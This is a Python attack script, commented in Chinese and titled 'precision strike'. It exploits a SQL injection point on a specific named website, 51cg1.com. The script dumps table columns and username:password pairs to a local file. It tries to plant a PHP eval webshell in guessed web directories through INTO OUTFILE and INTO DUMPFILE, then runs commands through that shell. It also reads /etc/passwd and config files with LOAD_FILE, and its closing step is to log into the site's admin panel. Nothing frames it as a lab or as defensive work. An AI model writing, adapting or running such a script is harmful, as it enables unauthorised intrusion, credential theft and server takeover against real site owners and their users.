# -*- coding: utf-8 -*-
"""
🎯 精确打击 - 针对已发现的表进行深度利用
"""

import requests
import re
import time

target = "http://51cg1.com"
sqli_point = "/index.php?p={}"
db_name = "web"

# 已发现的表
tables = ['User', 'user', 'Post', 'post', 'Comment', 'comment']

print("="*80)
print("🎯 PRECISION STRIKE - Targeted Exploitation")
print("="*80)
print(f"Target: {target}")
print(f"Database: {db_name}")
print(f"Tables: {tables}")
print()

# ============================================================================
# 1. 提取User表结构
# ============================================================================
print("[1] 分析User表结构")
print("-"*80)

for table in ['User', 'user']:
    print(f"\n分析表: {table}")
    
    try:
        # 获取列名
        payload = f"-1 UNION SELECT 1,group_concat(column_name),3,4,5 FROM information_schema.columns WHERE table_name='{table}' AND table_schema='{db_name}'--"
        url = target + sqli_point.format(payload)
        response = requests.get(url, timeout=10)
        
        # 提取列名
        columns = re.findall(r'(\w+)', response.text)
        columns = [c for c in columns if len(c) > 2 and c not in ['the', 'and', 'for']]
        
        if columns:
            print(f"  ✅ 列名: {columns[:20]}")
            
            # 保存列名
            with open(f"columns_{table}.txt", "w") as f:
                f.write("\n".join(columns))
            
            # 尝试提取数据
            print(f"\n  [提取数据]")
            
            # 尝试常见的用户名/密码列组合
            possible_combos = [
                ('username', 'password'),
                ('user', 'pass'),
                ('name', 'password'),
                ('login', 'pwd'),
                ('email', 'password'),
                ('id', 'password'),
            ]
            
            for col1, col2 in possible_combos:
                if col1 in [c.lower() for c in columns] and col2 in [c.lower() for c in columns]:
                    try:
                        payload = f"-1 UNION SELECT 1,group_concat({col1},':',{col2}),3,4,5 FROM {table} LIMIT 10--"
                        url = target + sqli_point.format(payload)
                        response = requests.get(url, timeout=10)
                        
                        # 查找凭证
                        creds = re.findall(r'([\w@.]+):([a-f0-9]{32,}|[\w!@#$%^&*]+)', response.text, re.IGNORECASE)
                        
                        if creds:
                            print(f"  🔥🔥🔥 找到凭证！({col1}:{col2})")
                            for username, password in creds[:5]:
                                print(f"    {username} : {password}")
                            
                            # 保存
                            with open("precision_credentials.txt", "a") as f:
                                for username, password in creds:
                                    f.write(f"{username}:{password}\n")
                            
                            break
                    except Exception as e:
                        pass
            
            # 尝试提取所有数据
            print(f"\n  [提取前5行数据]")
            try:
                # 使用前几个列
                cols_to_extract = columns[:5]
                cols_str = ','.join(cols_to_extract)
                
                payload = f"-1 UNION SELECT 1,group_concat({cols_str}),3,4,5 FROM {table} LIMIT 5--"
                url = target + sqli_point.format(payload)
                response = requests.get(url, timeout=10)
                
                print(f"  数据预览: {response.text[:500]}")
            except:
                pass
            
            break  # 找到一个有效的表就停止
    except Exception as e:
        print(f"  错误: {e}")

# ============================================================================
# 2. 尝试提取配置信息
# ============================================================================
print("\n\n[2] 尝试提取配置信息")
print("-"*80)

config_queries = [
    ("数据库配置", "SELECT @@datadir"),
    ("数据库用户", "SELECT user()"),
    ("数据库版本", "SELECT version()"),
    ("当前数据库", "SELECT database()"),
]

for desc, query in config_queries:
    try:
        print(f"\n{desc}:")
        payload = f"-1 UNION SELECT 1,({query}),3,4,5--"
        url = target + sqli_point.format(payload)
        response = requests.get(url, timeout=10)
        
        # 提取结果
        result = re.search(r'<[^>]*>([^<]+)</[^>]*>', response.text)
        if result:
            print(f"  ✅ {result.group(1)}")
    except:
        pass

# ============================================================================
# 3. 尝试写入Webshell (多种方法)
# ============================================================================
print("\n\n[3] 尝试写入Webshell")
print("-"*80)

webshell_code = "<?php @eval($_POST['cmd']); ?>"

# 方法1: INTO OUTFILE
print("\n[方法1] INTO OUTFILE")
web_dirs = [
    '/var/www/html',
    '/usr/share/nginx/html',
    '/www/wwwroot/51cg1.com',
    '/home/www/51cg1.com',
]

for web_dir in web_dirs:
    for filename in ['shell.php', 's.php', 'test.php', 'info.php']:
        try:
            print(f"  尝试: {web_dir}/{filename}")
            
            payload = f"1 UNION SELECT 1,'{webshell_code}',3,4,5 INTO OUTFILE '{web_dir}/{filename}'--"
            url = target + sqli_point.format(payload)
            requests.get(url, timeout=5)
            
            # 测试
            time.sleep(0.5)
            shell_url = f"{target}/{filename}"
            test = requests.post(shell_url, data={'cmd': 'echo SUCCESS'}, timeout=3)
            
            if 'SUCCESS' in test.text:
                print(f"  🔥🔥🔥 成功！URL: {shell_url}")
                
                # 执行测试命令
                for cmd in ['id', 'whoami', 'pwd']:
                    r = requests.post(shell_url, data={'cmd': cmd}, timeout=3)
                    print(f"    {cmd}: {r.text[:100]}")
                
                break
        except:
            pass

# 方法2: INTO DUMPFILE
print("\n[方法2] INTO DUMPFILE")
for web_dir in web_dirs[:2]:
    try:
        print(f"  尝试: {web_dir}/shell2.php")
        
        payload = f"1 UNION SELECT 1,'{webshell_code}',3,4,5 INTO DUMPFILE '{web_dir}/shell2.php'--"
        url = target + sqli_point.format(payload)
        requests.get(url, timeout=5)
        
        # 测试
        time.sleep(0.5)
        shell_url = f"{target}/shell2.php"
        test = requests.post(shell_url, data={'cmd': 'echo SUCCESS'}, timeout=3)
        
        if 'SUCCESS' in test.text:
            print(f"  🔥🔥🔥 成功！URL: {shell_url}")
            break
    except:
        pass

# ============================================================================
# 4. 读取敏感文件
# ============================================================================
print("\n\n[4] 读取敏感文件")
print("-"*80)

files_to_read = [
    '/etc/passwd',
    '/var/www/html/config.inc.php',
    '/var/www/html/config.php',
    '/usr/share/nginx/html/config.inc.php',
    '/www/wwwroot/51cg1.com/config.inc.php',
]

for file_path in files_to_read:
    try:
        print(f"\n读取: {file_path}")
        
        payload = f"-1 UNION SELECT 1,LOAD_FILE('{file_path}'),3,4,5--"
        url = target + sqli_point.format(payload)
        response = requests.get(url, timeout=10)
        
        # 检查内容
        if len(response.text) > 1000 and ('root:' in response.text or 'password' in response.text.lower()):
            print(f"  🔥 成功！")
            print(f"  内容: {response.text[:300]}")
            
            # 保存
            filename = file_path.replace('/', '_')
            with open(f"file_{filename}.txt", "w") as f:
                f.write(response.text)
    except:
        pass

# ============================================================================
# 5. 总结
# ============================================================================
print("\n" + "="*80)
print("🎯 精确打击完成")
print("="*80)

print(f"\n生成的文件:")
print(f"  - columns_*.txt - 表结构")
print(f"  - precision_credentials.txt - 提取的凭证")
print(f"  - file_*.txt - 读取的文件")

print(f"\n下一步:")
print(f"1. 检查 precision_credentials.txt 中的凭证")
print(f"2. 尝试登录后台: https://51cg1.com/admin")
print(f"3. 如果有webshell，执行命令获取权限")

print("\n" + "="*80)
